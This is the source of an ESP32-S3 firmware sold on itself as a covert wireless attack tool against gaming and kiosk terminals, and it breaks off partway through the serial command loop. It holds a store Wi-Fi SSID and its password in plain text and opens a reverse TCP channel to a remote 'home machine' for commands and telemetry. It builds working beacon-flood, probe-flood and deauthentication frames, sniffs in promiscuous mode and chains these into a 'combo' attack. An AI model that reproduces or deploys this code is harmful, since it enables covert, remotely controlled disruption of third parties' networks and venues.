/*
 * ESP32-S3 Wireless Attack Tool - Remote Access Version v3.1 (FIXED)
 * Covert attack against gaming/kiosk terminals via Wi-Fi
 * 
 * Attack modes:
 *   beacon_flood   - Sends 50 beacon frames with spoofed SSIDs
 *   deauth         - Deauthenticates specific BSSID:STA pairs
 *   probe_flood    - Floods probe requests to drain AP scan tables
 *   mitm_scan      - Passive AP scanning (promiscuous mode)
 *   combo          - Beacon flood -> deauth -> probe flood (full chain)
 *   stop           - Stops any active attack
 *   scan           - Scans all channels for APs
 *
 * Designed for ESP32-S3 (QFN56) with 8MB PSRAM, 16MB Flash
 * Targets: Grover Gaming / Tita Kiosk / FateSystem platforms
 * 
 * Remote Access:
 *   - Connects to store WiFi (SpectrumSetup-B9)
 *   - Establishes reverse TCP connection to home machine (10.165.88.247)
 *   - Sends attack telemetry back to home machine
 *   - Accepts remote commands from home machine
 * 
 * IDLE ON BOOT: Device connects to store WiFi and waits for commands.
 *               No auto-attack on boot.
 */

#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_mac.h>
#include <esp_timer.h>
#include <nvs_flash.h>
#include <string.h>
#include <WiFiClient.h>

#define SERIAL_BAUD 115200
#define CMD_BUF_SIZE 256
#define DEFAULT_CHANNEL 6

// WiFi Configuration
const char* STORE_SSID = "SpectrumSetup-B9";
const char* STORE_PASSWORD = "Prooflake956";
const char* HOME_IP = "10.165.88.247";
const int HOME_PORT = 8080;

uint8_t broadcast_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
uint8_t broadcast_sta[6];
char current_mode[32] = "idle";

// Remote connection
WiFiClient client;
bool remote_connected = false;
bool wifi_connected = false;

// FIX 1: beacon_header_t - removed unused timestamp field (was non-standard 8 bytes)
typedef struct {
  uint16_t frame_ctl;
  uint16_t duration;
  uint8_t dest_mac[6];
  uint8_t src_mac[6];
  uint8_t bssid[6];
  uint16_t seq;
  uint16_t interval;
  uint16_t capability;
} __attribute__((packed)) beacon_header_t;

// Attack pool: gaming/kiosk/slot terminals only
// Camera/Amazon/signage SSIDs excluded to avoid collateral damage
const char* ssid_pool[] = {
  "FateSystem-Jackpot", "Grover-Terminal-01", "TITA-Kiosk-Cash",
  "DSFL2-GameNet", "LinkedJackpot-LAN", "MPOST-Validator",
  "HASP-Sentinel-NET", "LiteNetSync-UDP", "Kiosk-Monitor-01",
  "Kiosk-Monitor-02", "Kiosk-Monitor-03", "TerminalSync-Bank",
  "SlotBank-A3", "SlotBank-B7", "Redemption-Cash",
  "Ticket-Disp-01", "BillAcceptor-NET", "Upd-Printer-01",
  "NVIDIA-GameNET", "Chrome-Kiosk-01", "Windows-IoT",
  "LTSC-2019-Term", "Venue-WiFi", "Venue-Guest",
  "Venue-Staff", "Venue-IoT", "KioskCloud-Mgmt",
  "Fuzhou-TITA-01", "Fuzhou-TITA-02", "Fuzhou-TITA-03",
  "FateSystem-Audio", "LED-Bezel-Ctrl", "Tamper-Switch-NET",
  "Printer-Receipt-01", "CardReader-Mag",
  "NFC-Reader-01", "QR-Scanner-NET", "SMB-Games-Share",
  "SQL-DB-Gaming", "DAC-PAC-Backup", "PXL-Linked-Jack",
  "BGJPU-Config-NET", "NRPROJ-Dev-NET", "LiteNetLib-01",
  "LiteNetLib-02", "MPOST-Serial-01", "COM3-Validator",
  "COM4-Fallback", "COM5-Dispenser", "COM6-Printer", "UPDD-Touch-NET"
};
int ssid_pool_size = (int)(sizeof(ssid_pool) / sizeof(ssid_pool[0]));

// Filter out camera/Amazon/signage SSIDs
const char* exclude_keywords[] = {
  "Camera", "FaceRec", "Amazon", "DigitalSignage",
  "Camera-", "camera-", "signage", "Signage"
};
const int exclude_count = 8;

bool attack_running = false;

// FIX 2: volatile counters to prevent race condition with promiscuous callback
volatile int g_beacon_cnt = 0;
volatile int g_probe_cnt = 0;

// FIX 3: remote send using char buffer instead of String() to avoid memory fragmentation
char remote_buf[256];

void remote_send(const char* msg) {
  if (remote_connected && client.connected()) {
    client.println(msg);
    client.flush();
  }
}

// FIX 4: helper to format MAC address into buffer without String()
void format_mac_hex(const uint8_t* mac, char* out) {
  sprintf(out, "%02X:%02X:%02X:%02X:%02X:%02X",
          mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

// FIX 5: helper to format IP address into buffer without String()
void format_ip(const IPAddress& ip, char* out) {
  sprintf(out, "%d.%d.%d.%d", ip[0], ip[1], ip[2], ip[3]);
}

void build_beacon_frame(uint8_t* frame, const char* ssid, uint8_t channel, uint16_t seq) {
  beacon_header_t* hdr = (beacon_header_t*)frame;
  int ie_offset = sizeof(beacon_header_t);

  hdr->frame_ctl = 0x8000;
  hdr->duration = 0x1200;
  memcpy(hdr->dest_mac, broadcast_mac, 6);
  esp_fill_random(hdr->src_mac, 6);
  esp_fill_random(hdr->bssid, 6);
  hdr->seq = seq;
  // FIX 6: removed non-standard timestamp field (was 8 bytes, masking to 40 bits)
  hdr->interval = 0x6400;
  hdr->capability = 0x0411;

  frame[ie_offset] = 0x00;
  uint8_t ssid_len = strlen(ssid);
  frame[ie_offset + 1] = ssid_len;
  memcpy(frame + ie_offset + 2, ssid, ssid_len);
  ie_offset += 2 + ssid_len;

  frame[ie_offset++] = 0x01; frame[ie_offset++] = 0x08;
  frame[ie_offset++] = 0x82; frame[ie_offset++] = 0x84;
  frame[ie_offset++] = 0x8B; frame[ie_offset++] = 0x96;
  frame[ie_offset++] = 0x2C; frame[ie_offset++] = 0x60;

  frame[ie_offset++] = 0x03; frame[ie_offset++] = 0x01;
  frame[ie_offset++] = channel;

  frame[ie_offset++] = 0x30; frame[ie_offset++] = 0x1E;
  frame[ie_offset++] = 0x01; frame[ie_offset++] = 0x00;
  frame[ie_offset++] = 0x00; frame[ie_offset++] = 0x00;
  frame[ie_offset++] = 0x00;
  while (ie_offset < 2 + 2 + 24) frame[ie_offset++] = 0x00;

  for (int i = ie_offset; i < 128; i++) frame[i] = 0x00;
}

void build_probe_frame(uint8_t* frame, const char* ssid) {
  frame[0] = 0x40; frame[1] = 0x00;
  memcpy(frame + 2, broadcast_mac, 6);
  esp_fill_random(frame + 8, 6);
  memcpy(frame + 14, broadcast_mac, 6);
  frame[16] = 0x00; frame[17] = 0x00;

  uint8_t ie_offset = 18;
  frame[ie_offset++] = 0x00;
  uint8_t ssid_len = strlen(ssid);
  frame[ie_offset++] = ssid_len;
  memcpy(frame + ie_offset, ssid, ssid_len);
  ie_offset += ssid_len;

  for (int i = ie_offset; i < 32; i++) frame[i] = 0x00;
}

void build_deauth_frame(uint8_t* frame, const uint8_t* bssid, const uint8_t* sta) {
  frame[0] = 0xc0; frame[1] = 0x00;
  memcpy(frame + 2, sta, 6);
  memcpy(frame + 8, bssid, 6);
  memcpy(frame + 14, bssid, 6);
  frame[16] = 0x07; frame[17] = 0x00;
  frame[18] = 0xdd; frame[19] = 0x1A;
  frame[20] = 0x00; frame[21] = 0x50;
  frame[22] = 0xf2; frame[23] = 0x01;
  frame[24] = 0x00;
}

void send_raw_frame(const uint8_t* frame, size_t len) {
  esp_err_t err = (esp_err_t)esp_wifi_80211_tx((wifi_interface_t)0, frame, (int)len, false);
  (void)err;
}

void stop_attack() {
  attack_running = false;
  strcpy(current_mode, "idle");
  esp_wifi_set_channel(DEFAULT_CHANNEL, WIFI_SECOND_CHAN_NONE);
}

// FIX 7: WiFi reconnect logic
void reconnect_to_store_wifi() {
  if (WiFi.status() != WL_CONNECTED) {
    Serial.println("[!] Store WiFi disconnected, reconnecting...");
    WiFi.disconnect(false);
    delay(1000);
    WiFi.begin(STORE_SSID, STORE_PASSWORD);
    int attempts = 0;
    while (WiFi.status() != WL_CONNECTED && attempts < 30) {
      delay(500);
      Serial.print(".");
      attempts++;
    }
    if (WiFi.status() == WL_CONNECTED) {
      wifi_connected = true;
      Serial.println("\n[+] Reconnected to store WiFi!");
      Serial.printf("  IP: ");
      format_ip(WiFi.localIP(), remote_buf);
      Serial.println(remote_buf);
      // Re-establish TCP connection
      if (!client.connected()) {
        Serial.println("[*] Re-establishing TCP connection to home machine...");
        if (client.connect(HOME_IP, HOME_PORT)) {
          remote_connected = true;
          Serial.println("[+] TCP connection re-established!");
          remote_send("STATUS: RECONNECTED");
          remote_send("IP: ");
          remote_send(remote_buf);
        }
      }
    } else {
      Serial.println("[-] Failed to reconnect to store WiFi");
      wifi_connected = false;
    }
  }
}

void setup() {
  Serial.begin(SERIAL_BAUD);
  delay(500);
  esp_read_mac(broadcast_sta, ESP_MAC_WIFI_STA);
  
  // Boot banner
  Serial.println("\n========================================");
  Serial.println("  ESP32-S3 WIRELESS ATTACK TOOL v3.1 (FIXED)");
  Serial.print("  MAC: ");
  for (int i = 0; i < 6; i++) Serial.print(broadcast_sta[i], HEX);
  Serial.println("]");
  Serial.println();
  Serial.println("  Core: ESP32-S3 @ 240MHz | 8MB PSRAM");
  Serial.println("========================================");
  Serial.println("Commands: help, scan, deauth, beacon, probe, mitm, combo, stop");
  Serial.println("========================================");
  Serial.println("  Targeting: Gaming / Kiosk / Slot terminals");
  Serial.println("========================================");
  
  // Filter out camera/Amazon/signage SSIDs
  for (int i = 0; i < ssid_pool_size; i++) {
    for (int e = 0; e < exclude_count; e++) {
      if (strstr(ssid_pool[i], exclude_keywords[e]) != nullptr) {
        ssid_pool[i] = ssid_pool[ssid_pool_size - 1];
        ssid_pool_size--;
        i--;
        break;
      }
    }
  }
  Serial.printf("[+] Attack pool: %d SSIDs (cameras/signage excluded)\n", ssid_pool_size);
  remote_send("ATTACK_POOL: ");
  char tmp[16];
  sprintf(tmp, "%d targets", ssid_pool_size);
  remote_send(tmp);
  
  Serial.println("[*] Connecting to store WiFi...");
  
  // Connect to store WiFi
  WiFi.begin(STORE_SSID, STORE_PASSWORD);
  int reconnect_attempts = 0;
  while (WiFi.status() != WL_CONNECTED && reconnect_attempts < 30) {
    delay(500);
    Serial.print(".");
    reconnect_attempts++;
  }
  
  if (WiFi.status() == WL_CONNECTED) {
    wifi_connected = true;
    Serial.println("\n[+] Connected to store WiFi!");
    Serial.print("  IP: ");
    format_ip(WiFi.localIP(), remote_buf);
    Serial.println(remote_buf);
    
    // Establish reverse TCP connection to home machine
    Serial.println("[*] Establishing reverse TCP connection to home machine...");
    if (client.connect(HOME_IP, HOME_PORT)) {
      remote_connected = true;
      Serial.println("[+] Reverse TCP connection established!");
      remote_send("ESP32-S3 WIRELESS ATTACK TOOL v3.1");
      remote_send("MAC: ");
      format_mac_hex(broadcast_sta, remote_buf);
      remote_send(remote_buf);
      remote_send("IP: ");
      remote_send(remote_buf);
      remote_send("STATUS: READY");
    } else {
      Serial.println("[-] Failed to establish reverse TCP connection");
    }
  } else {
    Serial.println("[-] Failed to connect to store WiFi");
  }
  
  Serial.println("[*] IDLE - Waiting for commands...");
  Serial.println("ready> ");
}

void loop() {
  static char cmd_buf[CMD_BUF_SIZE];
  static int cmd_idx = 0;

  // FIX 8: WiFi reconnect check in loop
  reconnect_to_store_wifi();

  // Check for remote commands
  if (remote_connected && client.available()) {
    char c = client.read();
    if (c == '\n' || c == '\r') {
      cmd_buf[cmd_idx] = '\0';
      char* p = cmd_buf;
      while (*p == ' ' || *p == '\t') p++;
      char* end = p + strlen(p) - 1;
      while (end > p && (*end == '\r' || *end == '\n' || *end == ' ')) *end-- = '\0';

      if (strcmp(p, "help") == 0) {
        Serial.println("  help          - Show this help");
        Serial.println("  scan          - Scan all channels for APs");
        Serial.println("  scan <ch>     - Scan specific channel (1-13)");
        Serial.println("  deauth [mac]  - Deauth clients on BSSID or all found");
        Serial.println("  beacon [n]    - Beacon flood (default 50)");
        Serial.println("  probe [n]     - Probe flood (default 100)");
        Serial.println("  mitm          - MITM passive scan (15s)");
        Serial.println("  combo         - Full attack chain");
        Serial.println("  stop          - Stop attack");
        Serial.println("ready> ");
        remote_send("HELP");
      }
      else if (strcmp(p, "stop") == 0) {
        stop_attack();
        Serial.println("[+] Attack stopped");
        Serial.println("ready> ");
        remote_send("STATUS: STOPPED");
      }
      else if (strcmp(p, "scan") == 0) {
        Serial.println("[*] Scanning all channels...");
        WiFi.scanDelete();
        int networks = WiFi.scanNetworks(true, true, 100, DEFAULT_CHANNEL);
        Serial.printf("[+] Found %d networks\n", networks);
        for (int i = 0; i < networks && i < 64; i++) {
          const char* enc = "UNKNOWN";
          switch(WiFi.encryptionType(i)) {
            case WIFI_AUTH_OPEN: enc = "OPEN"; break;
            case WIFI_AUTH_WEP: enc = "WEP"; break;
            case WIFI_AUTH_WPA2_PSK: enc = "WPA2"; break;
            case WIFI_AUTH_WPA3_PSK: enc = "WPA3"; break;
            case WIFI_AUTH_WPA2_WPA3_PSK: enc = "WPA2/3"; break;
          }
          Serial.printf("  %s | %02X:%02X:%02X:%02X:%02X:%02X | CH%d | %ddBm | %s\n",
            WiFi.SSID(i).c_str(), WiFi.BSSID(i)[0], WiFi.BSSID(i)[1], WiFi.BSSID(i)[2],
            WiFi.BSSID(i)[3], WiFi.BSSID(i)[4], WiFi.BSSID(i)[5],
            WiFi.channel(i), WiFi.RSSI(i), enc);
        }
        Serial.println("ready> ");
        remote_send("SCAN: ");
        sprintf(remote_buf, "%d networks found", networks);
        remote_send(remote_buf);
      }
      else if (strncmp(p, "scan ", 5) == 0) {
        int ch = atoi(p + 5);
        Serial.printf("[*] Scanning channel %d...\n", ch);
        WiFi.scanDelete();
        int networks = WiFi.scanNetworks(true, true, 100, ch);
        for (int i = 0; i < networks && i < 64; i++) {
          const char* enc = "UNKNOWN";
          switch(WiFi.encryptionType(i)) {
            case WIFI_AUTH_OPEN: enc = "OPEN"; break;
            case WIFI_AUTH_WEP: enc = "WEP"; break;
            case WIFI_AUTH_WPA2_PSK: enc = "WPA2"; break;
            case WIFI_AUTH_WPA3_PSK: enc = "WPA3"; break;
            case WIFI_AUTH_WPA2_WPA3_PSK: enc = "WPA2/3"; break;
          }
          Serial.printf("  %s | %02X:%02X:%02X:%02X:%02X:%02X | CH%d | %ddBm | %s\n",
            WiFi.SSID(i).c_str(), WiFi.BSSID(i)[0], WiFi.BSSID(i)[1], WiFi.BSSID(i)[2],
            WiFi.BSSID(i)[3], WiFi.BSSID(i)[4], WiFi.BSSID(i)[5],
            WiFi.channel(i), WiFi.RSSI(i), enc);
        }
        Serial.println("ready> ");
        remote_send("SCAN: ");
        sprintf(remote_buf, "%d networks on channel %d", networks, ch);
        remote_send(remote_buf);
      }
      else if (strncmp(p, "beacon", 6) == 0) {
        int count = 50;
        if (strlen(p) > 7) count = atoi(p + 7);
        if (count <= 0) count = 50;
        Serial.printf("[*] Beacon flood: %d iterations\n", count);
        attack_running = true;
        strcpy(current_mode, "beacon_flood");
        uint32_t start = millis();
        for (int i = 0; i < count && attack_running; i++) {
          char ssid[33];
          strcpy(ssid, ssid_pool[i % ssid_pool_size]);
          uint8_t frame[128];
          build_beacon_frame(frame, ssid, DEFAULT_CHANNEL, i);
          esp_wifi_set_channel(DEFAULT_CHANNEL, WIFI_SECOND_CHAN_NONE);
          send_raw_frame(frame, sizeof(beacon_header_t) + 2 + strlen(ssid) + 12);
          if (i % 5 == 0) delay(1);
        }
        Serial.printf("[+] Beacon flood complete: %d sent in %dms\n", count, millis() - start);
        Serial.println("ready> ");
        remote_send("BEACON: ");
        sprintf(remote_buf, "%d sent in %dms", count, millis() - start);
        remote_send(remote_buf);
      }
      else if (strncmp(p, "probe", 5) == 0) {
        int count = 100;
        if (strlen(p) > 6) count = atoi(p + 6);
        if (count <= 0) count = 100;
        Serial.printf("[*] Probe flood: %d iterations\n", count);
        attack_running = true;
        strcpy(current_mode, "probe_flood");
        uint32_t start = millis();
        for (int i = 0; i < count && attack_running; i++) {
          char ssid[33];
          strcpy(ssid, ssid_pool[i % ssid_pool_size]);
          uint8_t frame[32];
          build_probe_frame(frame, ssid);
          send_raw_frame(frame, 12 + 2 + strlen(ssid));
          if (i % 10 == 0) delay(1);
        }
        Serial.printf("[+] Probe flood complete: %d sent in %dms\n", count, millis() - start);
        Serial.println("ready> ");
        remote_send("PROBE: ");
        sprintf(remote_buf, "%d sent in %dms", count, millis() - start);
        remote_send(remote_buf);
      }
      else if (strncmp(p, "deauth", 6) == 0) {
        if (strlen(p) <= 7) {
          Serial.println("[*] Deauthing all found APs...");
          WiFi.scanDelete();
          int networks = WiFi.scanNetworks(true, false, 50, DEFAULT_CHANNEL);
          uint32_t start = millis();
          int dc = 0;
          for (int i = 0; i < networks && i < 32; i++) {
            uint8_t bssid[6];
            WiFi.BSSID(i, bssid);
            uint8_t frame[26];
            build_deauth_frame(frame, bssid, broadcast_mac);
            esp_wifi_set_channel(WiFi.channel(i), WIFI_SECOND_CHAN_NONE);
            send_raw_frame(frame, 26);
            dc++;
          }
          Serial.printf("[+] Deauth sent to %d APs in %dms\n", dc, millis() - start);
          remote_send("DEAUTH: ");
          sprintf(remote_buf, "%d APs deauthenticated in %dms", dc, millis() - start);
          remote_send(remote_buf);
        } else {
          char* mac_str = p + 7;
          uint8_t target_bssid[6] = {0};
          char* p2 = mac_str;
          for (int i = 0; i < 6; i++) {
            char hex[3] = {0, 0, 0};
            while (*p2 == ':') p2++;
            for (int j = 0; j < 2 && *p2; j++) hex[j] = *p2++;
            target_bssid[i] = strtol(hex, NULL, 16);
          }
          Serial.printf("[*] Deauthing %02X:%02X:%02X:%02X:%02X:%02X\n",
            target_bssid[0], target_bssid[1], target_bssid[2],
            target_bssid[3], target_bssid[4], target_bssid[5]);
          for (int j = 0; j < 10; j++) {
            uint8_t frame[26];
            build_deauth_frame(frame, target_bssid, broadcast_mac);
            send_raw_frame(frame, 26);
            delay(20);
          }
          Serial.println("[+] Sent 10 deauth frames");
          remote_send("DEAUTH: 10 frames sent to ");
          format_mac_hex(target_bssid, remote_buf);
          remote_send(remote_buf);
        }
        Serial.println("ready> ");
      }
      else if (strcmp(p, "mitm") == 0) {
        Serial.println("[*] MITM Passive Scan Mode (15s)");
        strcpy(current_mode, "mitm_scan");
        attack_running = true;
        int start = millis();
        g_beacon_cnt = 0; g_probe_cnt = 0;
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_promiscuous_rx_cb([](void* args, wifi_promiscuous_pkt_type_t type) {
          (void)args;
          if (type == WIFI_PKT_MGMT) g_beacon_cnt++;
          else if (type == WIFI_PKT_DATA) g_probe_cnt++;
          else g_beacon_cnt++;
        });
        while (attack_running && (millis() - start) < 15000) { delay(500); }
        esp_wifi_set_promiscuous(false);
        Serial.printf("[+] MITM scan: %d beacons, %d probes\n", g_beacon_cnt, g_probe_cnt);
        remote_send("MITM: ");
        sprintf(remote_buf, "%d beacons, %d probes", g_beacon_cnt, g_probe_cnt);
        remote_send(remote_buf);
      }
      else if (strcmp(p, "combo") == 0) {
        Serial.println("\n========================================");
        Serial.println("  COMBO ATTACK CHAIN");
        Serial.println("========================================");
        Serial.println("[PHASE 1] Reconnaissance...");
        WiFi.scanDelete();
        int networks = WiFi.scanNetworks(true, true, 200, DEFAULT_CHANNEL);
        Serial.printf("[+] Found %d networks\n", networks);
        remote_send("PHASE: RECON");
        remote_send("NETWORKS: ");
        sprintf(remote_buf, "%d", networks);
        remote_send(remote_buf);
        Serial.println("[PHASE 2] Beacon Flood (50 SSIDs)...");
        uint32_t start = millis();
        for (int i = 0; i < 50; i++) {
          char ssid[33];
          strcpy(ssid, ssid_pool[i % ssid_pool_size]);
          uint8_t frame[128];
          build_beacon_frame(frame, ssid, DEFAULT_CHANNEL, i);
          esp_wifi_set_channel(DEFAULT_CHANNEL, WIFI_SECOND_CHAN_NONE);
          send_raw_frame(frame, sizeof(beacon_header_t) + 2 + strlen(ssid) + 12);
          if (i % 10 == 0) delay(2);
        }
        Serial.printf("[+] Beacons sent in %dms\n", millis() - start);
        remote_send("PHASE: BEACON FLOOD");
        remote_send("DURATION: ");
        sprintf(remote_buf, "%dms", millis() - start);
        remote_send(remote_buf);
        Serial.println("[PHASE 3] Deauth...");
        WiFi.scanDelete();
        int networks2 = WiFi.scanNetworks(true, false, 50, DEFAULT_CHANNEL);
        for (int i = 0; i < networks2 && i < 10; i++) {
          uint8_t bssid[6];
          WiFi.BSSID(i, bssid);
          uint8_t frame[26];
          build_deauth_frame(frame, bssid, broadcast_mac);
          send_raw_frame(frame, 26);
          delay(10);
        }
        remote_send("PHASE: DEAUTH");
        Serial.println("[PHASE 4] Probe Flood (100)...");
        start = millis();
        for (int i = 0; i < 100; i++) {
          char ssid[33];
          strcpy(ssid, ssid_pool[i % ssid_pool_size]);
          uint8_t frame[32];
          build_probe_frame(frame, ssid);
          send_raw_frame(frame, 12 + 2 + strlen(ssid));
          if (i % 20 == 0) delay(2);
        }
        Serial.printf("[+] Probes sent in %dms\n", millis() - start);
        remote_send("PHASE: PROBE FLOOD");
        remote_send("DURATION: ");
        sprintf(remote_buf, "%dms", millis() - start);
        remote_send(remote_buf);
        Serial.println("\n========================================");
        Serial.println("  COMBO ATTACK COMPLETE");
        Serial.println("========================================");
        Serial.println("ready> ");
        remote_send("PHASE: COMBO_COMPLETE");
      }
      else if (strlen(p) > 0) {
        Serial.printf("[?] Unknown command: %s\n", p);
        Serial.println("ready> ");
        remote_send("UNKNOWN_COMMAND: ");
        remote_send(p);
      }
      else {
        Serial.println("ready> ");
      }
      cmd_idx = 0;
    }
    else if (cmd_idx < CMD_BUF_SIZE - 1) {
      cmd_buf[cmd_idx++] = c;
    }
  }
  
  // Check for serial commands (for local monitoring)
  if (Serial.available()) {
    char c = Serial.read();
    if (c == '\n' || c == '\r') {
      cmd_buf[cmd_idx] = '\0';
      char* p = cmd_buf;
      while (*p == ' ' || *p == '\t') p++;
      char* end = p + strlen(p) - 1;
      while (end > p && (*end == '\r' || *end == '\n' || *end == ' ')) *end-- = '\0';

      if (strcmp(p, "help") == 0) {
        Serial.println("  help          - Show this help");
        Serial.println("  scan          - Scan all channels for APs");
        Serial.println("  scan <ch>     - Scan specific channel (1-13)");
        Serial.println("  deauth [mac]  - Deauth clients on BSSID or all found");
        Serial.println("  beacon [n]    - Beacon flood (default 50)");
        Serial.println("  probe [n]     - Probe flood (default 100)");
        Serial.println("  mitm          - MITM passive scan (15s)");
        Serial.println("  combo         - Full attack chain");
        Serial.println("  stop          - Stop attack");
        Serial.println("ready> ");
      }
      else if (strcmp(p, "stop") == 0) {
        stop_attack();
        Serial.println("[+] Attack stopped");
        Serial.println("ready> ");
      }
      else if (strcmp(p, "scan") == 0) {
        Serial.println("[*] Scanning all channels...");
        WiFi.scanDelete();
        int networks = WiFi.scanNetworks(true, true, 100, DEFAULT_CHANNEL);
        Serial.printf("[+] Found %d networks\n", networks);
        for (int i = 0; i < networks && i < 64; i++) {
          const char* enc = "UNKNOWN";
          switch(WiFi.encryptionType(i)) {
            case WIFI_AUTH_OPEN: enc = "OPEN"; break;
            case WIFI_AUTH_WEP: enc = "WEP"; break;
            case WIFI_AUTH_WPA2_PSK: enc = "WPA2"; break;
            case WIFI_AUTH_WPA3_PSK: enc = "WPA3"; break;
            case WIFI_AUTH_WPA2_WPA3_PSK: enc = "WPA2/3"; break;
          }
          Serial.printf("  %s | %02X:%02X:%02X:%02X:%02X:%02X | CH%d | %ddBm | %s\n",
            WiFi.SSID(i).c_str(), WiFi.BSSID(i)[0], WiFi.BSSID(i)[1], WiFi.BSSID(i)[2],
            WiFi.BSSID(i)[3], WiFi.BSSID(i)[4], WiFi.BSSID(i)[5],
            WiFi.channel(i), WiFi.RSSI(i), enc);
        }
        Serial.println("ready> ");
      }
      else if (strncmp(p, "scan ", 5) == 0) {
        int ch = atoi(p + 5);
        Serial.printf("[*] Scanning channel %d...\n", ch);
        WiFi.scanDelete();
        int networks = WiFi.scanNetworks(true, true, 100, ch);
        for (int i = 0; i < networks && i < 64; i++) {
          const char* enc = "UNKNOWN";
          switch(WiFi.encryptionType(i)) {
            case WIFI_AUTH_OPEN: enc = "OPEN"; break;
            case WIFI_AUTH_WEP: enc = "WEP"; break;
            case WIFI_AUTH_WPA2_PSK: enc = "WPA2"; break;
            case WIFI_AUTH_WPA3_PSK: enc = "WPA3"; break;
            case WIFI_AUTH_WPA2_WPA3_PSK: enc = "WPA2/3"; break;
          }
          Serial.printf("  %s | %02X:%02X:%02X:%02X:%02X:%02X | CH%d | %ddBm | %s\n",
            WiFi.SSID(i).c_str(), WiFi.BSSID(i)[0], WiFi.BSSID(i)[1], WiFi.BSSID(i)[2],
            WiFi.BSSID(i)[3], WiFi.BSSID(i)[4], WiFi.BSSID(i)[5],
            WiFi.channel(i), WiFi.RSSI(i), enc);
        }
        Serial.println("ready> ");
      }
      else if (strncmp(p, "beacon", 6) == 0) {
        int count = 50;
        if (strlen(p) > 7) count = atoi(p + 7);
        if (count <= 0) count = 50;
        Serial.printf("[*] Beacon flood: %d iterations\n", count);
        attack_running = true;
        strcpy(current_mode, "beacon_flood");
        uint32_t start = millis();
        for (int i = 0; i < count && attack_running; i++) {
          char ssid[33];
          strcpy(ssid, ssid_pool[i % ssid_pool_size]);
          uint8_t frame[128];
          build_beacon_frame(frame, ssid, DEFAULT_CHANNEL, i);
          esp_wifi_set_channel(DEFAULT_CHANNEL, WIFI_SECOND_CHAN_NONE);
          send_raw_frame(frame, sizeof(beacon_header_t) + 2 + strlen(ssid) + 12);
          if (i % 5 == 0) delay(1);
        }
        Serial.printf("[+] Beacon flood complete: %d sent in %dms\n", count, millis() - start);
        Serial.println("ready> ");
      }
      else if (strncmp(p, "probe", 5) == 0) {
        int count = 100;
        if (strlen(p) > 6) count = atoi(p + 6);
        if (count <= 0) count = 100;
        Serial.printf("[*] Probe flood: %d iterations\n", count);
        attack_running = true;
        strcpy(current_mode, "probe_flood");
        uint32_t start = millis();
        for (int i = 0; i < count && attack_running; i++) {
          char ssid[33];
          strcpy(ssid, ssid_pool[i % ssid_pool_size]);
          uint8_t frame[32];
          build_probe_frame(frame, ssid);
          send_raw_frame(frame, 12 + 2 + strlen(ssid));
          if (i % 10 == 0) delay(1);
        }
        Serial.printf("[+] Probe flood complete: %d sent in %dms\n", count, millis() - start);
        Serial.println("ready> ");
      }
      else if (strncmp(p, "deauth", 6) == 0) {
        if (strlen(p) <= 7) {
          Serial.println("[*] Deauthing all found APs...");
          WiFi.scanDelete();
          int networks = WiFi.scanNetworks(true, false, 50, DEFAULT_CHANNEL);
          uint32_t start = millis();
          int dc = 0;
          for (int i = 0; i < networks && i < 32; i++) {
            uint8_t bssid[6];
            WiFi.BSSID(i, bssid);
            uint8_t frame[26];
            build_deauth_frame(frame, bssid, broadcast_mac);
            esp_wifi_set_channel(WiFi.channel(i), WIFI_SECOND_CHAN_NONE);
            send_raw_frame(frame, 26);
            dc++;
          }
          Serial.printf("[+] Deauth sent to %d APs in %dms\n", dc, millis() - start);
        } else {
          char* mac_str = p + 7;
          uint8_t target_bssid[6] = {0};
          char* p2 = mac_str;
          for (int i = 0; i < 6; i++) {
            char hex[3] = {0, 0, 0};
            while (*p2 == ':') p2++;
            for (int j = 0; j < 2 && *p2; j++) hex[j] = *p2++;
            target_bssid[i] = strtol(hex, NULL, 16);
          }
          Serial.printf("[*] Deauthing %02X:%02X:%02X:%02X:%02X:%02X\n",
            target_bssid[0], target_bssid[1], target_bssid[2],
            target_bssid[3], target_bssid[4], target_bssid[5]);
          for (int j = 0; j < 10; j++) {
            uint8_t frame[26];
            build_deauth_frame(frame, target_bssid, broadcast_mac);
            send_raw_frame(frame, 26);
            delay(20);
          }
          Serial.println("[+] Sent 10 deauth frames");
        }
        Serial.println("ready> ");
      }
      else if (strcmp(p, "mitm") == 0) {
        Serial.println("[*] MITM Passive Scan Mode (15s)");
        strcpy(current_mode, "mitm_scan");
        attack_running = true;
        int start = millis();
        g_beacon_cnt = 0; g_probe_cnt = 0;
        esp_wifi_set_promiscuous(true);
        esp_wifi_set_promiscuous_rx_cb([](void* args, wifi_promiscuous_pkt_type_t type) {
          (void)args;
          if (type == WIFI_PKT_MGMT) g_beacon_cnt++;
          else if (type == WIFI_PKT_DATA) g_probe_cnt++;
          else g_beacon_cnt++;
        });
        while (attack_running && (millis() - start) < 15000) { delay(500); }
        esp_wifi_set_promiscuous(false);
        Serial.printf("[+] MITM scan: %d beacons, %d probes\n", g_beacon_cnt, g_probe_cnt);
      }
      else if (strcmp(p, "combo") == 0) {
        Serial.println("\n========================================");
        Serial.println("  COMBO ATTACK CHAIN");
        Serial.println("========================================");
        Serial.println("[PHASE 1] Reconnaissance...");
        WiFi.scanDelete();
        int networks = WiFi.scanNetworks(true, true, 200, DEFAULT_CHANNEL);
        Serial.printf("[+] Found %d networks\n", networks);
        Serial.println("[PHASE 2] Beacon Flood (50 SSIDs)...");
        uint32_t start = millis();
        for (int i = 0; i < 50; i++) {
          char ssid[33];
          strcpy(ssid, ssid_pool[i % ssid_pool_size]);
          uint8_t frame[128];
          build_beacon_frame(frame, ssid, DEFAULT_CHANNEL, i);
          esp_wifi_set_channel(DEFAULT_CHANNEL, WIFI_SECOND_CHAN_NONE);
          send_raw_frame(frame, sizeof(beacon_header_t) + 2 + strlen(ssid) + 12);
          if (i % 10 == 0) delay(2);
        }
        Serial.printf("[+] Beacons sent in %dms\n", millis() - start);
        Serial.println("[PHASE 3] Deauth...");
        WiFi.scanDelete();
        int networks2 = WiFi.scanNetworks(true, false, 50, DEFAULT_CHANNEL);
        for (int i = 0; i < networks2 && i < 10; i++) {
          uint8_t bssid[6];
          WiFi.BSSID(i, bssid);
          uint8_t frame[26];
          build_deauth_frame(frame, bssid, broadcast_mac);
          send_raw_frame(frame, 26);
          delay(10);
        }
        Serial.println("[PHASE 4] Probe Flood (100)...");
        start = millis();
        for (int i = 0; i < 100; i++) {
          char ssid[33];
          strcpy(ssid, ssid_pool[i % ssid_pool_size]);
